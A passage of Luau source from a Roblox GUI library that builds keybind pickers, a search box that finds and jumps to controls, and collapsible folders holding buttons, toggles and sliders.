		end)

		clearBtn.MouseButton1Click:Connect(function()
			tb.Text    = ""
			currentVal = ""
			if callback then pcall(callback, "") end
		end)
		clearBtn.MouseEnter:Connect(function()
			if _cxImg then twFast(_cxImg, { ImageColor3 = T.ACCENT }) else clearBtn.TextColor3 = T.ACCENT end
		end)
		clearBtn.MouseLeave:Connect(function()
			if _cxImg then twFast(_cxImg, { ImageColor3 = T.TEXT_DIM }) else clearBtn.TextColor3 = T.TEXT_DIM end
		end)

		findable(labelText or "Input", cont)
		updateCanvas()
		local TB = {}
		function TB:Get(): string return currentVal end
		function TB:Set(v: string) currentVal = v; tb.Text = v end
		return TB
	end

	function Win:Keybind(labelText: string, default: Enum.KeyCode?, callback: (Enum.KeyCode?) -> (), icon: string?)
		local boundKey: Enum.KeyCode? = default
		local listening: boolean      = false
		local conn: RBXScriptConnection?

		local cont: Frame = Instance.new("Frame")
		cont.Size             = UDim2.new(1, 0, 0, 34)
		cont.BackgroundColor3 = T.SURFACE
		cont.LayoutOrder      = nxt()
		cont.Parent           = scroll
		_style(cont)

		local textOffsetL = 10
		local iconId = _icon(icon)
		if iconId then
			local ico = _makeIcon(cont, iconId, 14, T.TEXT_DIM)
			ico.Position = UDim2.new(0, 8, 0.5, -7)
			ico.ZIndex   = cont.ZIndex + 1
			textOffsetL  = 28
		end

		local lblFrame: Frame = Instance.new("Frame")
		lblFrame.Size                  = UDim2.new(1, -(textOffsetL + 78), 1, -6)
		lblFrame.Position              = UDim2.new(0, textOffsetL, 0, 3)
		lblFrame.BackgroundTransparency = 1
		lblFrame.ZIndex                = cont.ZIndex + 1
		lblFrame.Parent                = cont

		local lbl: TextLabel = Instance.new("TextLabel")
		lbl.Size                  = UDim2.new(1, 0, 1, 0)
		lbl.BackgroundTransparency = 1
		lbl.Text                  = labelText or "Keybind"
		lbl.Font                  = Enum.Font.GothamBold
		lbl.TextColor3            = T.TEXT
		lbl.TextXAlignment        = Enum.TextXAlignment.Left
		lbl.ZIndex                = cont.ZIndex + 1
		lbl.Parent                = lblFrame
		-- the name keeps its size and wraps; the row is as tall as the lines need (the key button stays centered)
		local function fit(w: number)
			local th = _fitLabel(lbl, rowWidth(w) - (textOffsetL + 78), _STEPS.row)
			cont.Size = UDim2.new(1, 0, 0, _rowHeight(th, 34, _ROW_PAD))
		end
		track(fit)

		local keyBtn: TextButton = Instance.new("TextButton")
		keyBtn.Size               = UDim2.new(0, 44, 0, 22)
		keyBtn.AnchorPoint        = Vector2.new(1, 0.5)
		keyBtn.Position           = UDim2.new(1, -30, 0.5, 0)
		keyBtn.BackgroundColor3   = T.SURFACE2
		keyBtn.Text               = boundKey and boundKey.Name or "NONE"
		keyBtn.Font               = Enum.Font.GothamBold
		keyBtn.TextScaled         = true
		keyBtn.TextColor3         = T.ACCENT
		keyBtn.ZIndex             = cont.ZIndex + 2
		keyBtn.Parent             = cont
		_corner(keyBtn, 4)
		_stroke(keyBtn, T.BORDER, 1)
		local kbsc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", keyBtn)
		kbsc.MinTextSize = 8
		kbsc.MaxTextSize = 10

		local clrBtn: TextButton = Instance.new("TextButton")
		clrBtn.Size               = UDim2.new(0, 22, 0, 22)
		clrBtn.AnchorPoint        = Vector2.new(1, 0.5)
		clrBtn.Position           = UDim2.new(1, -4, 0.5, 0)
		clrBtn.BackgroundColor3   = T.SURFACE2
		clrBtn.Text               = ""
		clrBtn.ZIndex             = cont.ZIndex + 2
		clrBtn.Parent             = cont
		_corner(clrBtn, 4)
		_stroke(clrBtn, T.BORDER, 1)
		local _kxId = _icon("x")
		local _kxImg: ImageLabel
		if _kxId then
			_kxImg = _makeIcon(clrBtn, _kxId, 11, T.TEXT_DIM)
			_kxImg.AnchorPoint = Vector2.new(0.5, 0.5)
			_kxImg.Position    = UDim2.new(0.5, 0, 0.5, 0)
			_kxImg.ZIndex      = clrBtn.ZIndex + 1
		else
			clrBtn.Text       = "✕"
			clrBtn.Font       = Enum.Font.GothamBold
			clrBtn.TextScaled = true
			clrBtn.TextColor3 = T.TEXT_DIM
			local csc2: UITextSizeConstraint = Instance.new("UITextSizeConstraint", clrBtn)
			csc2.MinTextSize = 8
			csc2.MaxTextSize = 10
		end

		local function stopListening()
			listening       = false
			keyBtn.Text     = boundKey and boundKey.Name or "NONE"
			keyBtn.TextColor3 = T.ACCENT
			local s = keyBtn:FindFirstChildOfClass("UIStroke")
			if s then s.Color = T.BORDER end
			if conn then conn:Disconnect(); conn = nil end
		end

		keyBtn.MouseButton1Click:Connect(function()
			if listening then stopListening(); return end
			listening       = true
			keyBtn.Text     = "..."
			keyBtn.TextColor3 = T.TEXT_DIM
			local s = keyBtn:FindFirstChildOfClass("UIStroke")
			if s then s.Color = T.ACCENT end

			conn = UIS.InputBegan:Connect(function(input: InputObject, gpe: boolean)
				if gpe then return end
				if input.UserInputType == Enum.UserInputType.Keyboard then
					boundKey = input.KeyCode
					if callback then pcall(callback, boundKey) end
					stopListening()
				end
			end)
		end)

		clrBtn.MouseButton1Click:Connect(function()
			boundKey = nil
			stopListening()
			if callback then pcall(callback, nil) end
		end)

		keyBtn.MouseEnter:Connect(function() twFast(keyBtn, { BackgroundColor3 = T.BORDER }) end)
		keyBtn.MouseLeave:Connect(function() twFast(keyBtn, { BackgroundColor3 = T.SURFACE2 }) end)
		clrBtn.MouseEnter:Connect(function()
			twFast(clrBtn, { BackgroundColor3 = T.ACCENT })
			if _kxImg then twFast(_kxImg, { ImageColor3 = T.TEXT }) else clrBtn.TextColor3 = T.TEXT end
		end)
		clrBtn.MouseLeave:Connect(function()
			twFast(clrBtn, { BackgroundColor3 = T.SURFACE2 })
			if _kxImg then twFast(_kxImg, { ImageColor3 = T.TEXT_DIM }) else clrBtn.TextColor3 = T.TEXT_DIM end
		end)

		findable(labelText or "Keybind", cont)
		updateCanvas()
		local K = {}
		function K:Get(): Enum.KeyCode? return boundKey end
		function K:Set(v: Enum.KeyCode?) boundKey = v; keyBtn.Text = v and v.Name or "NONE" end
		return K
	end

	-- A search box: typing lists the windows, folders and controls (of every window but the search window) that have the
	-- words in their name, each with where it is. Tapping a result jumps to it (see _searchJump); nothing is pressed.
	-- Returns { Get(), Set(text), Clear() }. Library:CreateSearch makes a window of its own with one.
	function Win:SearchBox(placeholder: string?)
		local box: Frame = Instance.new("Frame")
		box.Name             = "SearchBox"
		box.Size             = UDim2.new(1, 0, 0, 34)
		box.BackgroundColor3 = T.BG
		box.LayoutOrder      = nxt()
		box.Parent           = scroll
		_corner(box, 6); _stroke(box, T.BORDER, 1)

		local left = 10
		local searchIconId = _icon("search")
		if searchIconId then
			local ico = _makeIcon(box, searchIconId, 14, T.ACCENT)
			ico.Position = UDim2.new(0, 8, 0.5, -7)
			ico.ZIndex   = box.ZIndex + 1
			left         = 28
		end

		local input: TextBox = Instance.new("TextBox")
		input.Name                   = "SearchInput"
		input.Size                   = UDim2.new(1, -(left + 28), 1, -6)
		input.Position               = UDim2.new(0, left, 0, 3)
		input.BackgroundTransparency = 1
		input.Text                   = ""
		input.PlaceholderText        = placeholder or "Search..."
		input.PlaceholderColor3      = T.TEXT_DIM
		input.Font                   = Enum.Font.Gotham
		input.TextScaled             = true
		input.TextColor3             = T.TEXT
		input.ClearTextOnFocus       = false
		input.TextXAlignment         = Enum.TextXAlignment.Left
		input.ZIndex                 = box.ZIndex + 1
		input.Parent                 = box
		local isc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", input)
		isc.MinTextSize = 8
		isc.MaxTextSize = 12

		-- the cross that empties the box: only there while the box has something in it
		local clear: TextButton = Instance.new("TextButton")
		clear.Name                   = "SearchClear"
		clear.Size                   = UDim2.new(0, 20, 0, 20)
		clear.AnchorPoint            = Vector2.new(1, 0.5)
		clear.Position               = UDim2.new(1, -4, 0.5, 0)
		clear.BackgroundTransparency = 1
		clear.Text                   = ""
		clear.Visible                = false
		clear.ZIndex                 = box.ZIndex + 2
		clear.Parent                 = box
		local clearIconId = _icon("x")
		local clearImg: ImageLabel? = nil
		if clearIconId then
			clearImg = _makeIcon(clear, clearIconId, 10, T.TEXT_DIM)
			clearImg.AnchorPoint = Vector2.new(0.5, 0.5)
			clearImg.Position    = UDim2.new(0.5, 0, 0.5, 0)
			clearImg.ZIndex      = clear.ZIndex + 1
		else
			clear.Text       = "✕"
			clear.Font       = Enum.Font.GothamBold
			clear.TextScaled = true
			clear.TextColor3 = T.TEXT_DIM
			local csc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", clear)
			csc.MinTextSize = 8
			csc.MaxTextSize = 10
		end

		input.Focused:Connect(function()
			twFast(box, { BackgroundColor3 = T.SURFACE2 })
			local s = box:FindFirstChildOfClass("UIStroke")
			if s then s.Color = T.ACCENT end
		end)
		input.FocusLost:Connect(function()
			twFast(box, { BackgroundColor3 = T.BG })
			local s = box:FindFirstChildOfClass("UIStroke")
			if s then s.Color = T.BORDER end
		end)
		clear.MouseEnter:Connect(function()
			if clearImg then twFast(clearImg, { ImageColor3 = T.ACCENT }) else clear.TextColor3 = T.ACCENT end
		end)
		clear.MouseLeave:Connect(function()
			if clearImg then twFast(clearImg, { ImageColor3 = T.TEXT_DIM }) else clear.TextColor3 = T.TEXT_DIM end
		end)
		clear.MouseButton1Click:Connect(function() input.Text = "" end)

		-- the line under the box: what to do, that nothing was found, or how many more there are than are listed
		local note: TextLabel = Instance.new("TextLabel")
		note.Name                   = "SearchNote"
		note.Size                   = UDim2.new(1, 0, 0, 22)
		note.BackgroundTransparency = 1
		note.Text                   = ""
		note.Font                   = Enum.Font.GothamMedium
		note.TextColor3             = T.TEXT_DIM
		note.TextXAlignment         = Enum.TextXAlignment.Center
		note.LayoutOrder            = nxt()
		note.Parent                 = scroll

		-- the results are rows of a list of their own, which is one row of the window's list
		local results: Frame = Instance.new("Frame")
		results.Name                   = "SearchResults"
		results.Size                   = UDim2.new(1, 0, 0, 0)
		results.BackgroundTransparency = 1
		results.Visible                = false
		results.LayoutOrder            = nxt()
		results.Parent                 = scroll
		local resultsLayout: UIListLayout = Instance.new("UIListLayout")
		resultsLayout.Padding   = UDim.new(0, 4)
		resultsLayout.SortOrder = Enum.SortOrder.LayoutOrder
		resultsLayout.Parent    = results

		local rows: {any} = {}   -- one { row, nameL, pathL } for each result listed

		-- A result is as wide as a button. The name keeps its size and wraps (a few lines at most), the place it is in goes
		-- under it in a smaller size, and the row is as tall as the two need.
		local function fitRow(r: any, w: number)
			local room = rowWidth(w) - 34
			local nameH = math.ceil(_fitLabel(r.nameL, room, _STEPS.row))
			local pathH = math.ceil(_fitLabel(r.pathL, room, _STEPS.path))
			r.nameL.Size     = UDim2.new(1, -34, 0, nameH)
			r.pathL.Position = UDim2.new(0, 10, 0, 7 + nameH)
			r.pathL.Size     = UDim2.new(1, -34, 0, pathH)
			r.row.Size       = UDim2.new(1, 0, 0, 5 + nameH + 2 + pathH + 5)
		end
		local function fitAll(w: number)
			local th = _fitLabel(note, rowWidth(w), _STEPS.note)
			note.Size = UDim2.new(1, 0, 0, _rowHeight(th, 22, 6))
			local total = 0
			for i, r in ipairs(rows) do
				fitRow(r, w)
				total += r.row.Size.Y.Offset + (i > 1 and 4 or 0)
			end
			results.Size = UDim2.new(1, 0, 0, total)
		end
		track(fitAll)

		local function makeRow(i: number, item: any): any
			local row: TextButton = Instance.new("TextButton")
			row.Name             = "SearchResult"
			row.Size             = UDim2.new(1, 0, 0, 34)
			row.BackgroundColor3 = T.SURFACE
			row.Text             = ""
			row.LayoutOrder      = i
			row.Parent           = results
			_style(row)

			local nameL: TextLabel = Instance.new("TextLabel")
			nameL.Name                   = "ResultName"
			nameL.Position               = UDim2.new(0, 10, 0, 5)
			nameL.BackgroundTransparency = 1
			nameL.Text                   = item.name
			nameL.Font                   = Enum.Font.GothamBold
			nameL.TextColor3             = T.TEXT
			nameL.TextXAlignment         = Enum.TextXAlignment.Left
			nameL.TextYAlignment         = Enum.TextYAlignment.Top
			nameL.ZIndex                 = row.ZIndex + 1
			nameL.Parent                 = row

			local pathL: TextLabel = Instance.new("TextLabel")
			pathL.Name                   = "ResultPath"
			pathL.BackgroundTransparency = 1
			pathL.Text                   = item.path
			pathL.Font                   = Enum.Font.Gotham
			pathL.TextColor3             = T.TEXT_DIM
			pathL.TextXAlignment         = Enum.TextXAlignment.Left
			pathL.TextYAlignment         = Enum.TextYAlignment.Top
			pathL.ZIndex                 = row.ZIndex + 1
			pathL.Parent                 = row

			local arr: TextLabel = Instance.new("TextLabel")
			arr.Size               = UDim2.new(0, 16, 1, 0)
			arr.AnchorPoint        = Vector2.new(1, 0.5)
			arr.Position           = UDim2.new(1, -6, 0.5, 0)
			arr.BackgroundTransparency = 1
			arr.Text               = "›"
			arr.Font               = Enum.Font.GothamBold
			arr.TextScaled         = true
			arr.TextColor3         = T.ACCENT
			arr.ZIndex             = row.ZIndex + 1
			arr.Parent             = row
			local asc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", arr)
			asc.MinTextSize = 8
			asc.MaxTextSize = 18

			row.MouseEnter:Connect(function()       twFast(row, { BackgroundColor3 = T.SURFACE2 }) end)
			row.MouseLeave:Connect(function()       twFast(row, { BackgroundColor3 = T.SURFACE })  end)
			row.MouseButton1Down:Connect(function() twFast(row, { BackgroundColor3 = T.ACCENT })   end)
			row.MouseButton1Up:Connect(function()
				task.delay(0.12, function() twFast(row, { BackgroundColor3 = T.SURFACE }) end)
			end)
			row.MouseButton1Click:Connect(function() _searchJump(item.win, item.entry) end)
			return { row = row, nameL = nameL, pathL = pathL }
		end

		-- list again: what is typed decides what the rows are
		local function refresh()
			local text = input.Text
			clear.Visible = text ~= ""
			for _, r in ipairs(rows) do r.row:Destroy() end
			rows = {}
			local say: string? = nil
			if not string.find(text, "%S") then
				say = "Type to search"
			else
				local found = _searchFilter(text, _searchItems())
				if #found == 0 then
					say = "Nothing found"
				else
					if #found > _SEARCH_LIMIT then say = "+" .. (#found - _SEARCH_LIMIT) .. " more, type more letters" end
					for i = 1, math.min(#found, _SEARCH_LIMIT) do rows[i] = makeRow(i, found[i]) end
				end
			end
			if say then note.Text = say end
			note.Visible    = say ~= nil
			results.Visible = #rows > 0
			fitAll(winData.w)
			updateCanvas()
		end
		input:GetPropertyChangedSignal("Text"):Connect(refresh)

		-- what is found changes (a control added, a window closed or renamed): list again, once for a bunch of changes
		local view: any = { alive = true }
		local pending = false
		function view.changed()
			if not view.alive or pending then return end
			pending = true
			task.defer(function()
				pending = false
				if view.alive then refresh() end
			end)
		end
		table.insert(_searchViews, view)
		table.insert(winData.closers, function()
			view.alive = false
			for i, v in ipairs(_searchViews) do
				if v == view then
					table.remove(_searchViews, i)
					break
				end
			end
		end)

		refresh()
		local B = {}
		function B:Get(): string return input.Text end
		function B:Set(v: string) input.Text = v or "" end
		function B:Clear() input.Text = "" end
		return B
	end

	function Win:CreateFolder(folderName: string, folderIcon: string?)
		local tabBtn: TextButton = Instance.new("TextButton")
		tabBtn.Size             = UDim2.new(1, 0, 0, 30)
		tabBtn.BackgroundColor3 = T.SURFACE2
		tabBtn.Text             = ""
		tabBtn.LayoutOrder      = nxt()
		tabBtn.Parent           = scroll
		_style(tabBtn)

		local fTextOffL = 10
		local ficId = _icon(folderIcon)
		if ficId then
			local ico = _makeIcon(tabBtn, ficId, 12, T.TEXT_DIM)
			ico.Position = UDim2.new(0, 8, 0.5, -6)
			ico.ZIndex   = tabBtn.ZIndex + 1
			fTextOffL    = 24
		end

		local tabLbl: TextLabel = Instance.new("TextLabel")
		tabLbl.Size               = UDim2.new(1, -(fTextOffL + 6), 1, -4)
		tabLbl.Position           = UDim2.new(0, fTextOffL, 0, 2)
		tabLbl.BackgroundTransparency = 1
		tabLbl.Text               = "▶  " .. (folderName or "Folder")
		tabLbl.Font               = Enum.Font.GothamBold
		tabLbl.TextColor3         = T.TEXT_DIM
		tabLbl.TextXAlignment     = Enum.TextXAlignment.Left
		tabLbl.ZIndex             = tabBtn.ZIndex + 1
		tabLbl.Parent             = tabBtn
		-- a long folder name wraps and the tab grows with it (also each time the arrow in front of it changes)
		local function fitTab(w: number)
			local th = _fitLabel(tabLbl, rowWidth(w) - (fTextOffL + 6), _STEPS.row)
			tabBtn.Size = UDim2.new(1, 0, 0, _rowHeight(th, 30, 10))
		end
		track(fitTab)

		-- "holder" is the clipped, animated shell around the folder body. It has NO
		-- layout of its own, so the accent bar can sit here without being treated as
		-- a list item. (The bar used to live inside the list layout: as soon as the
		-- folder opened it took a full-height row and pushed every button, slider,
		-- toggle, etc. out of view.)
		local holder: Frame = Instance.new("Frame")
		holder.Size                   = UDim2.new(1, 0, 0, 0)
		holder.BackgroundColor3       = T.BG
		holder.BackgroundTransparency = 0.4
		holder.ClipsDescendants       = true
		holder.LayoutOrder            = nxt()
		holder.Parent                 = scroll
		_corner(holder, 5)

		local fBar: Frame = Instance.new("Frame")
		fBar.Size             = UDim2.new(0, 2, 1, -8)
		fBar.Position         = UDim2.new(0, 0, 0, 4)
		fBar.BackgroundColor3 = T.ACCENT
		fBar.BorderSizePixel  = 0
		fBar.Visible          = false
		fBar.Parent           = holder
		_corner(fBar, 1)

		-- "content" holds the folder's elements and is the only thing with the list layout
		local content: Frame = Instance.new("Frame")
		content.Size                   = UDim2.new(1, 0, 1, 0)
		content.BackgroundTransparency = 1
		content.BorderSizePixel        = 0
		content.Parent                 = holder

		local cLayout: UIListLayout = Instance.new("UIListLayout")
		cLayout.Padding   = UDim.new(0, 3)
		cLayout.SortOrder = Enum.SortOrder.LayoutOrder
		cLayout.Parent    = content

		local cPad: UIPadding = Instance.new("UIPadding")
		cPad.PaddingLeft   = UDim.new(0, 4)
		cPad.PaddingRight  = UDim.new(0, 0)
		cPad.PaddingTop    = UDim.new(0, 3)
		cPad.PaddingBottom = UDim.new(0, 3)
		cPad.Parent        = content

		local folderOpen = false
		local folderTween: Tween? = nil
		local targetH = 0
		local dropClosers: {() -> ()} = {}  -- every Dropdown in this folder adds a "close me" function here

		-- height needed to show the whole list: content + top/bottom padding (3 + 3)
		local function openHeight(): number
			return cLayout.AbsoluteContentSize.Y + 6
		end

		local function setFolderHeight(h: number, animate: boolean)
			targetH = h
			if folderTween then folderTween:Cancel(); folderTween = nil end
			local goal = UDim2.new(1, 0, 0, h)
			if animate then
				folderTween = TweenService:Create(holder,
					TweenInfo.new(0.22, Enum.EasingStyle.Quart, Enum.EasingDirection.Out),
					{ Size = goal })
				folderTween:Play()
			else
				holder.Size = goal
			end
		end

		-- While open, the folder follows its content (a dropdown unfolding, elements
		-- added later, ...) so nothing is ever clipped. Width-only changes are ignored.
		cLayout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
			if folderOpen and openHeight() ~= targetH then
				setFolderHeight(openHeight(), false)
			end
		end)

		tabBtn.MouseEnter:Connect(function()
			if not folderOpen then twFast(tabBtn, { BackgroundColor3 = T.BORDER }) end
		end)
		tabBtn.MouseLeave:Connect(function()
			if not folderOpen then twFast(tabBtn, { BackgroundColor3 = T.SURFACE2 }) end
		end)
		-- opens or closes the folder: a tap on its tab, or the search going to something inside it
		local function setOpen(open: boolean)
			folderOpen    = open
			tabLbl.Text   = (folderOpen and "▼  " or "▶  ") .. (folderName or "Folder")
			fitTab(winData.w)
			twFast(tabLbl, { TextColor3 = folderOpen and T.ACCENT or T.TEXT_DIM })
			twFast(tabBtn, { BackgroundColor3 = folderOpen and T.SURFACE or T.SURFACE2 })
			fBar.Visible  = folderOpen
			if folderOpen then
				setFolderHeight(openHeight(), true)
			else
				for _, collapse in ipairs(dropClosers) do collapse() end  -- reset open dropdowns
				setFolderHeight(0, true)
			end
			task.delay(0.25, updateCanvas)
		end
		tabBtn.MouseButton1Click:Connect(function() setOpen(not folderOpen) end)

		-- what the search knows of the folder: its name, whether it is open, how to open it. The folder itself is found in
		-- the window, and what is made in it is found in the folder (fFind).
		local folderRec = {
			name = folderName or "Folder",
			isOpen = function() return folderOpen end,
			open = function() setOpen(true) end,
		}
		findable(folderRec.name, tabBtn, function() return folderOpen and "SURFACE" or "SURFACE2" end)
		local function fFind(name: string?, row: any, glow: any?, extra: string?)
			findable(name, row, "SURFACE", folderRec, extra, glow)
		end

		local Folder = {}
		local _fOrder = 0
		local function fnxt() _fOrder += 1; return _fOrder end
		-- a row in a folder is as wide as the window's rows, less the padding on the left of the folder's content
		local function fRowWidth(w: number): number return rowWidth(w) - _FOLDER_PAD end

		local function _fStyle(obj: GuiObject) _corner(obj, 5); _stroke(obj) end

		function Folder:Button(text: string, callback: () -> (), icon: string?)
			local btn: TextButton = Instance.new("TextButton")
			btn.Size             = UDim2.new(1, 0, 0, 32)
			btn.BackgroundColor3 = T.SURFACE
			btn.Text             = ""
			btn.LayoutOrder      = fnxt()
			btn.Parent           = content
			_fStyle(btn)

			local tOffL = 8
			local bid = _icon(icon)
			if bid then
				local ico = _makeIcon(btn, bid, 12, T.ACCENT)
				ico.Position = UDim2.new(0, 6, 0.5, -6)
				ico.ZIndex   = btn.ZIndex + 1
				tOffL        = 22
			end

			local lblF: Frame = Instance.new("Frame")
			lblF.Size                  = UDim2.new(1, -(tOffL + 22), 1, -6)
			lblF.Position              = UDim2.new(0, tOffL, 0, 3)
			lblF.BackgroundTransparency = 1
			lblF.ZIndex                = btn.ZIndex + 1
			lblF.Parent                = btn

			local lbl: TextLabel = Instance.new("TextLabel")
			lbl.Size                  = UDim2.new(1, 0, 1, 0)
			lbl.BackgroundTransparency = 1
			lbl.Text                  = text or "Button"
			lbl.Font                  = Enum.Font.GothamBold
			lbl.TextColor3            = T.TEXT
			lbl.TextXAlignment        = Enum.TextXAlignment.Left
			lbl.ZIndex                = btn.ZIndex + 1
			lbl.Parent                = lblF
			local function fit(w: number)
				local th = _fitLabel(lbl, fRowWidth(w) - (tOffL + 22), _STEPS.row)
				btn.Size = UDim2.new(1, 0, 0, _rowHeight(th, 32, _ROW_PAD))
			end
			track(fit)

			local arr: TextLabel = Instance.new("TextLabel")
			arr.Size               = UDim2.new(0, 14, 1, 0)
			arr.AnchorPoint        = Vector2.new(1, 0.5)
			arr.Position           = UDim2.new(1, -4, 0.5, 0)
			arr.BackgroundTransparency = 1
			arr.Text               = "›"
			arr.Font               = Enum.Font.GothamBold
			arr.TextScaled         = true
			arr.TextColor3         = T.ACCENT
			arr.ZIndex             = btn.ZIndex + 1
			arr.Parent             = btn
			local fasc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", arr)
			fasc.MinTextSize = 8
			fasc.MaxTextSize = 16

			btn.MouseEnter:Connect(function()      twFast(btn, { BackgroundColor3 = T.SURFACE2 }) end)
			btn.MouseLeave:Connect(function()      twFast(btn, { BackgroundColor3 = T.SURFACE })  end)
			btn.MouseButton1Down:Connect(function() twFast(btn, { BackgroundColor3 = T.ACCENT }) end)
			btn.MouseButton1Up:Connect(function()
				task.delay(0.12, function() twFast(btn, { BackgroundColor3 = T.SURFACE }) end)
			end)
			btn.MouseButton1Click:Connect(function()
				if callback then pcall(callback) end
			end)
			fFind(text or "Button", btn)
			updateCanvas(); return btn
		end

		function Folder:Toggle(text: string, default: boolean, callback: (boolean) -> (), icon: string?)
			local state = default or false
			local row: TextButton = Instance.new("TextButton")
			row.Size             = UDim2.new(1, 0, 0, 32)
			row.BackgroundColor3 = T.SURFACE
			row.Text             = ""
			row.LayoutOrder      = fnxt()
			row.Parent           = content
			_fStyle(row)

			local tOffL = 8
			local tid = _icon(icon)
			if tid then
				local ico = _makeIcon(row, tid, 12, T.TEXT_DIM)
				ico.Position = UDim2.new(0, 6, 0.5, -6)
				ico.ZIndex   = row.ZIndex + 1
				tOffL        = 22
			end

			local lblF: Frame = Instance.new("Frame")
			lblF.Size                  = UDim2.new(1, -(tOffL + 44), 1, -6)
			lblF.Position              = UDim2.new(0, tOffL, 0, 3)
			lblF.BackgroundTransparency = 1
			lblF.ZIndex                = row.ZIndex + 1
			lblF.Parent                = row

			local lbl: TextLabel = Instance.new("TextLabel")
			lbl.Size                  = UDim2.new(1, 0, 1, 0)
			lbl.BackgroundTransparency = 1
			lbl.Text                  = text or "Toggle"
			lbl.Font                  = Enum.Font.GothamBold
			lbl.TextColor3            = T.TEXT
			lbl.TextXAlignment        = Enum.TextXAlignment.Left
			lbl.ZIndex                = row.ZIndex + 1
			lbl.Parent                = lblF
			local function fit(w: number)
				local th = _fitLabel(lbl, fRowWidth(w) - (tOffL + 44), _STEPS.row)
				row.Size = UDim2.new(1, 0, 0, _rowHeight(th, 32, _ROW_PAD))
			end
			track(fit)

			local pill: Frame = Instance.new("Frame")
			pill.Size             = UDim2.new(0, 30, 0, 16)
			pill.AnchorPoint      = Vector2.new(1, 0.5)
			pill.Position         = UDim2.new(1, -8, 0.5, 0)
			pill.BackgroundColor3 = state and T.ACCENT or T.SURFACE2
			pill.ZIndex           = row.ZIndex + 1
			pill.Parent           = row
			_corner(pill, 8)

			local knob: Frame = Instance.new("Frame")
			knob.Size             = UDim2.new(0, 10, 0, 10)
			knob.AnchorPoint      = Vector2.new(0.5, 0.5)
			knob.Position         = state and UDim2.new(1, -8, 0.5, 0) or UDim2.new(0, 8, 0.5, 0)
			knob.BackgroundColor3 = T.TEXT
			knob.ZIndex           = row.ZIndex + 2
			knob.Parent           = pill
			_corner(knob, 5)

			local function applyState()
				twMed(pill, { BackgroundColor3 = state and T.ACCENT or T.SURFACE2 })
				twMed(knob, { Position = state and UDim2.new(1, -8, 0.5, 0) or UDim2.new(0, 8, 0.5, 0) })
			end

			row.MouseEnter:Connect(function()    twFast(row, { BackgroundColor3 = T.SURFACE2 }) end)
			row.MouseLeave:Connect(function()    twFast(row, { BackgroundColor3 = T.SURFACE })  end)
			row.MouseButton1Click:Connect(function()
				state = not state; applyState()
				if callback then pcall(callback, state) end
			end)
			fFind(text or "Toggle", row)
			updateCanvas()
			local Tv = {}
			function Tv:Set(v) state = v; applyState() end
			function Tv:Get()  return state end
			return Tv
		end

		function Folder:Slider(text: string, min: number, max: number, default: number, callback: (number) -> ())
			min = min or 0; max = max or 100
			local val = math.clamp(default or min, min, max)

			local cont: Frame = Instance.new("Frame")
			cont.Size             = UDim2.new(1, 0, 0, 56)
			cont.BackgroundColor3 = T.SURFACE
			cont.LayoutOrder      = fnxt()
			cont.Parent           = content
			_fStyle(cont)

			local lblF: Frame = Instance.new("Frame")
			lblF.Size                  = UDim2.new(1, -56, 0, 18)
			lblF.Position              = UDim2.new(0, 8, 0, 5)
			lblF.BackgroundTransparency = 1
			lblF.Parent                = cont

			local tLbl: TextLabel = Instance.new("TextLabel")
			tLbl.Size                  = UDim2.new(1, 0, 1, 0)
			tLbl.BackgroundTransparency = 1
			tLbl.Text                  = text or "Slider"
			tLbl.Font                  = Enum.Font.GothamBold
			tLbl.TextColor3            = T.TEXT
			tLbl.TextXAlignment        = Enum.TextXAlignment.Left
			tLbl.Parent                = lblF

			local numBox: Frame = Instance.new("Frame")
			numBox.Size             = UDim2.new(0, 34, 0, 18)
			numBox.AnchorPoint      = Vector2.new(1, 0)
			numBox.Position         = UDim2.new(1, -8, 0, 5)
			numBox.BackgroundColor3 = T.SURFACE2
			numBox.BorderSizePixel  = 0
			numBox.Parent           = cont
			_corner(numBox, 4)

			local valTxt: TextBox = Instance.new("TextBox")
			valTxt.Size               = UDim2.new(1, -4, 1, -4)
			valTxt.Position           = UDim2.new(0, 2, 0, 2)
			valTxt.BackgroundTransparency = 1
			valTxt.Text               = tostring(val)
			valTxt.Font               = Enum.Font.GothamBold
			valTxt.TextScaled         = true
			valTxt.TextColor3         = T.ACCENT
			valTxt.ClearTextOnFocus   = false
			valTxt.TextXAlignment     = Enum.TextXAlignment.Center
			valTxt.TextYAlignment     = Enum.TextYAlignment.Center
			valTxt.Parent             = numBox
			local fvtsc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", valTxt)
			fvtsc.MinTextSize = 8
			fvtsc.MaxTextSize = 11

			local bar: Frame = Instance.new("Frame")
			bar.Size             = UDim2.new(1, -16, 0, 4)
			bar.Position         = UDim2.new(0, 8, 0, 40)
			bar.BackgroundColor3 = T.SURFACE2
			bar.Parent           = cont
			_corner(bar, 3)

			-- the title wraps and keeps its size: the room for it grows, and the bar and the row move down with it
			local function fit(w: number)
				local th = _fitLabel(tLbl, fRowWidth(w) - 56, _STEPS.row)
				local h = _rowHeight(th, 18, 2)
				lblF.Size    = UDim2.new(1, -56, 0, h)
				bar.Position = UDim2.new(0, 8, 0, 22 + h)
				cont.Size    = UDim2.new(1, 0, 0, 38 + h)
			end
			track(fit)

			local ip = (val - min) / (max - min)
			local fill: Frame = Instance.new("Frame")
			fill.Size             = UDim2.new(ip, 0, 1, 0)
			fill.BackgroundColor3 = T.ACCENT
			fill.Parent           = bar
			_corner(fill, 3)

			local knob: Frame = Instance.new("Frame")
			knob.Size             = UDim2.new(0, 10, 0, 10)
			knob.AnchorPoint      = Vector2.new(0.5, 0.5)
			knob.Position         = UDim2.new(ip, 0, 0.5, 0)
			knob.BackgroundColor3 = T.TEXT
			knob.ZIndex           = bar.ZIndex + 1
			knob.Parent           = bar
			_corner(knob, 5)
			_stroke(knob, T.ACCENT, 2)

			local sliderDrag = false
			local function setPos(pos: number)
				pos = math.clamp(pos, 0, 1)
				fill.Size = UDim2.new(pos, 0, 1, 0); knob.Position = UDim2.new(pos, 0, 0.5, 0)
				val = math.floor(min + pos * (max - min)); valTxt.Text = tostring(val)
				if callback then pcall(callback, val) end
			end

			bar.InputBegan:Connect(function(i) if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then sliderDrag = true; setPos((i.Position.X - bar.AbsolutePosition.X) / bar.AbsoluteSize.X) end end)
